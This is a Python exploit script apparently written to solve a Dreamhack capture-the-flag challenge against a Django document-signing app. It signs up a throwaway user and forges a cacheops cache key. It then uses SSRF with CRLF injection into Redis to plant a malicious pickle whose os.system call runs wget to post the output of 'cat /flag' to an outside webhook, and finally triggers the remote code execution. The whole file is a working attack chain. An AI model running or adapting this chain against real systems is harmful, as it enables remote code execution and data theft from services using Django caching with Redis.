import requests
import hashlib
import os
import pickle
import re
import string
import random

url = 'http://host3.dreamhack.games:19955/'
s = requests.Session()

# extract csrf token
def get_csrf(path):
    res = s.get(f'{url}/{path}')
    token = s.cookies.get("csrftoken")

    if not token:
        token = re.findall(r"name=['\"]csrfmiddlewaretoken['\"] value=['\"]([^'\"]+)['\"]", res.text)[0]
    
    return token

# cacheops cache-key computation
def sign_cache_key(pk):
    # md5 of str(sorted((name, class_path, attname, column) for field in Sign._meta.fields))
    SIGN_STAMP_FIELDS_HASH = "5445fd354593918fa754b54c9b629048"

    sql = (
        "SELECT `sign_service_sign`.`id`, `sign_service_sign`.`user_id`, "
        "`sign_service_sign`.`time`, `sign_service_sign`.`image` "
        "FROM `sign_service_sign` WHERE `sign_service_sign`.`id` = %s LIMIT 21" % pk
    )

    concat = (
        "django.db.models.query.QuerySet"
        "sign_service.models.Sign"
        + SIGN_STAMP_FIELDS_HASH
        + sql
        + "django.db.models.query.ModelIterable"
    )
    return "q:" + hashlib.md5(concat.encode()).hexdigest()

# login
creds = {
    'username': "".join(random.choice(string.ascii_lowercase) for _ in range(10)),
    'password': 'hacked'
}

res = s.post(url + "/signup/", data={
    "csrfmiddlewaretoken": get_csrf("/signup/"),
    "username": creds['username'],
    "password1": creds['password'],
    "password2": creds['password'],
})

assert "login" not in res.url
print("> Logged in")

# upload a sign to learn its pk
tiny_png_b64 = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII="

res = s.post(f"{url}/mysign/upload", data={
    "csrfmiddlewaretoken": get_csrf("/mysign/"),
    "uploadfile": f"data:image/png;base64,{tiny_png_b64}",
})

res = s.get(f"{url}/mysign/")

sign_id = re.findall(r"/sign/(\d+)", res.text)[0]
print("> Created sign id:", sign_id)

key = sign_cache_key(sign_id)
print("> Target cache key: %s" % key)

# build the poisoned signpath
def build_payload(key, cmd):
    class RCE:
        def __reduce__(self):
            return (os.system, (cmd,))

    payload = pickle.dumps(RCE(), protocol=2)

    # escape every byte as \xHH so its safe in redis
    payload = "".join("\\x%02x" % b for b in payload)

    injected_path = (
        "/x\n"
        "SELECT 1\n"
        f'EVAL "return redis.call(\'SET\',KEYS[1],ARGV[1])" 1 {key} "{payload}"\n'
    )

    return f"http://redis:6379{injected_path}"

webhook = 'https://sxzcwal.request.dreamhack.games'
cmd = 'cat /flag'
rce = 'wget -qO- --post-data="$(%s)" %s' % (cmd, webhook)

payload = build_payload(key, rce)

res = s.post(f"{url}/mysign/", data={
    "csrfmiddlewaretoken": get_csrf("/mysign/"),
    "signpath": payload,
})

print("> Poisoned signpath set")

# create a document to sign
res = s.post(f"{url}/document/create", data={
    "csrfmiddlewaretoken": get_csrf("/document/create"),
    "title": "a",
    "contents": "a",
})

res = s.get(f"{url}/document/")

doc_id = max([int(i) for i in re.findall(r"/document/(\d+)'", res.text)])
print("> Document id:", doc_id)

# SSRF -> poison redis
res = s.post(f"{url}/document/{doc_id}", data={
    "csrfmiddlewaretoken": get_csrf(f"/document/{doc_id}")
})

print("> triggered crlf injection into redis")

# trigger rce
res = s.get(f"{url}/sign/{sign_id}")

print("> triggered RCE")